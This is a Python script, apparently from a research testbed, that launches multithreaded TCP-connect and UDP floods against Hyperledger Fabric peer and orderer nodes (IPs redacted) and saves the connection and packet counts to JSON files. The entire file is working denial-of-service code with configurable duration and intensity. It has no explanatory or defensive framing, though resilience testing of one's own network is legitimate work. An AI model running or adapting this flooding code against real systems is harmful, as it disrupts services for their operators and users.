#!/usr/bin/env python3
import csv
import socket
import threading
import time
import json
import os
from datetime import datetime

TARGETS = {
    "peers": [
        {"name": "peer0.org1", "ip": "<PRIVATE_IP>",  "port": 7051},
        {"name": "peer0.org2", "ip": "<PRIVATE_IP>", "port": 8051},
        {"name": "peer0.org3", "ip": "<PRIVATE_IP>", "port": 9051},
    ],
    "orderers": [
        {"name": "orderer1", "ip": "<PRIVATE_IP>", "port": 7050},
        {"name": "orderer2", "ip": "<PRIVATE_IP>", "port": 8050},
        {"name": "orderer3", "ip": "<PRIVATE_IP>",  "port": 9050},
    ]
}

RESULTS_DIR = os.path.expanduser("~/DT-Fabric-IPFS-2026/resultats/ddos")
os.makedirs(RESULTS_DIR, exist_ok=True)

def tcp_flood(target, duration, intensity, results, attack_type):
    end_time = time.time() + duration
    count = 0
    errors = 0
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((target["ip"], target["port"]))
            s.close()
            count += 1
        except:
            errors += 1
    results.append({
        "target": target["name"],
        "ip": target["ip"],
        "port": target["port"],
        "attack_type": attack_type,
        "connections": count,
        "errors": errors,
        "duration": duration
    })

def udp_flood(target, duration, intensity, results, attack_type):
    end_time = time.time() + duration
    count = 0
    payload = b"X" * 1024
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(payload, (target["ip"], target["port"]))
            s.close()
            count += 1
        except:
            pass
    results.append({
        "target": target["name"],
        "ip": target["ip"],
        "port": target["port"],
        "attack_type": attack_type,
        "packets_sent": count,
        "duration": duration
    })

def run_attack(attack_type, duration=120, intensity=20):
    print(f"\n{'='*50}")
    print(f"ATTAQUE: {attack_type} - {duration}s - {intensity} threads/cible")
    print(f"Début: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"{'='*50}")

    results = []
    threads = []
    all_targets = TARGETS["peers"] + TARGETS["orderers"]

    for target in all_targets:
        for i in range(intensity):
            if attack_type in ["DDoS_TCP", "DDoS_HTTP"]:
                t = threading.Thread(target=tcp_flood, args=(target, duration, intensity, results, attack_type))
            else:
                t = threading.Thread(target=udp_flood, args=(target, duration, intensity, results, attack_type))
            threads.append(t)
            t.start()

    print(f"  {len(threads)} threads lancés sur {len(all_targets)} cibles")

    for t in threads:
        t.join()

    total = sum(r.get("connections", r.get("packets_sent", 0)) for r in results)
    print(f"\nRésultats {attack_type}:")
    print(f"  Total connexions/paquets: {total}")
    print(f"  Débit: {total/duration:.1f}/s")

    output = {
        "attack_type": attack_type,
        "timestamp": datetime.now().isoformat(),
        "duration": duration,
        "intensity": intensity,
        "threads": len(threads),
        "total_requests": total,
        "rate_per_second": round(total/duration, 2),
        "results_per_target": results
    }

    fname = f"{RESULTS_DIR}/{attack_type}_{datetime.now().strftime('%Y%m%d-%H%M%S')}.json"
    with open(fname, "w") as f:
        json.dump(output, f, indent=2)
    print(f"  Sauvegardé: {fname}")
    return output

if __name__ == "__main__":
    import sys
    attack_type = sys.argv[1] if len(sys.argv) > 1 else "DDoS_TCP"
    duration    = int(sys.argv[2]) if len(sys.argv) > 2 else 120
    intensity   = int(sys.argv[3]) if len(sys.argv) > 3 else 20
    run_attack(attack_type, duration, intensity)
